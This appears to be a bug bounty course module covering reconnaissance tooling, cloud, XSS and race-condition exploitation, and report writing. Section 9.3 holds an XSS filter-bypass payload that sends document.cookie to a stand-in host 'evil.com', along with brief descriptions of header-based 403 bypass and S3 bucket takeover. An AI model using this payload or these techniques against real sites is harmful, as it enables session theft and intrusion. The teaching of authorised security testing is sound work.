# 💰 Module 9 — Bug Bounty (Extended)

> **Level:** Advanced | **Focus:** Web & API Recon | **Outcome:** Financial ROI & Reputation

---

## 9.1 The Financial Reality of Bug Bounty
Bug Bounty is highly competitive. Standard vulnerabilities (like basic XSS) on public tier-1 programs are usually found within hours of a new feature going live. To succeed, you must hunt where others aren't looking:
*   **Deep Reconnaissance:** Finding unknown, forgotten assets.
*   **Business Logic Flaws:** Finding vulnerabilities that automated scanners physically cannot detect.
*   **Chaining Bugs:** Combining a low-impact bug (Open Redirect) with a medium-impact bug (SSRF) to create Critical-impact Remote Code Execution.

## 9.2 The Elite Reconnaissance Framework

You must automate your recon. Here is a blueprint for a continuous recon pipeline running on an external VPS (Virtual Private Server).

### 1. Apex Domain Discovery
Finding the acquisitions and subsidiaries of your target.
*   **Tools:** `Crunchbase`, `Amass` intel module.
*   *Action:* Map every ASN belonging to the parent corporation.

### 2. Subdomain Enumeration (Horizontal & Vertical)
*   **Passive:** `subfinder`, `github-search` (scanning github for hardcoded development subdomains).
*   **Active (Brute-forcing):** Using `puredns` with an elite wordlist (like `assetnote` best-dns-wordlist) resolved against millions of valid public resolvers.
*   **Permutations:** Using `Altdns` or `gotator` to randomly combine words (e.g., if you find `dev.target.com`, it will try `dev-api.target.com`, `api-dev.target.com`).

### 3. Port Scanning & Service Fingerprinting
*   **Naabu:** Fast SYN scanner to find open ports across thousands of subdomains.
*   **Httpx:** Taking open ports and probing them for HTTP servers, extracting the Title, Server Header, Status Code, and Tech Stack (Wappalyzer integration).

**Automation Bash Pipeline Example:**
```bash
#!/bin/bash
# Subfinder piped into httpx to find live applications
subfinder -d target.com -silent | httpx -silent -title -tech-detect -status-code > live_hosts.txt
```

### 4. Content Discovery (Fuzzing)
Finding hidden directories and APIs.
*   **Tools:** `ffuf` (Fuzz Faster U Fool) or `feroxbuster`.
*   *Strategy:* Don't just fuzz `/api/`. Fuzz `/api/v1/`, `/api/v2/`, `/api/internal/`. Look for 403 Forbidden responses—these often indicate sensitive areas that can be bypassed using headers like `X-Forwarded-For: 127.0.0.1`.

---

## 9.3 Advanced Exploitation Areas

### 1. Cloud-Native Vulnerabilities
Modern infrastructure uses AWS, Azure, and GCP.
*   **S3 Bucket Takeover:** Finding subdomains pointing to a deleted S3 bucket. You can claim the bucket name yourself and serve malicious JS to their domain.
*   **Cognito Misconfigurations:** Extracting AWS Cognito IDs from web traffic and using the AWS CLI to query for unauthenticated data or escalate privileges.

### 2. Advanced XSS (Cross-Site Scripting)
*   **Bypassing WAFs (Web Application Firewalls):** WAFs block `<script>alert(1)</script>`. They might not block `<svg/onload=fetch('//evil.com/?c='+document.cookie)>`.
*   **PostMessage Vulnerabilities:** Exploiting weak `window.postMessage` listeners in Single Page Applications (React/Vue).

### 3. Business Logic Vulnerabilities
*   **Race Conditions:** Exploiting multi-threading where checking a balance and withdrawing money happen separately. E.g., Sending 20 simultaneous HTTP POST requests to transfer $10 out of an account with $10 in it. The backend processes them concurrently, potentially moving $200 before the balance updates to $0.
    *   *Tool:* Burp Suite Turbo Intruder.

---

## 9.4 Writing the Professional Report

A great finding with a terrible report will get triaged poorly, delayed, and paid less. 

**Structure of a $5000+ Report:**
1.  **Title:** Impact-focused. (e.g., "Unauthenticated RCE via Server-Side Template Injection in /api/export").
2.  **Summary:** 2 sentences explaining the bug and the business impact.
3.  **Vulnerability Description:** Technical explanation of why the code is failing.
4.  **Steps to Reproduce:** Numbered, exact steps. Assume the triager is a junior analyst.
    *   Include a `curl` command to instantly trigger the bug.
5.  **Proof of Concept (PoC):** A video recording or clean screenshots highlighting the exploit.
6.  **Impact Analysis:** What can an attacker actually do? (Exfiltrate 1M user records, shut down the production database, etc.).
7.  **Remediation:** Provide the exact code fix or configuration change required.

> **Next → [10-lab-setup.md](10-lab-setup.md)** — Build your own targets to practice these attacks locally.
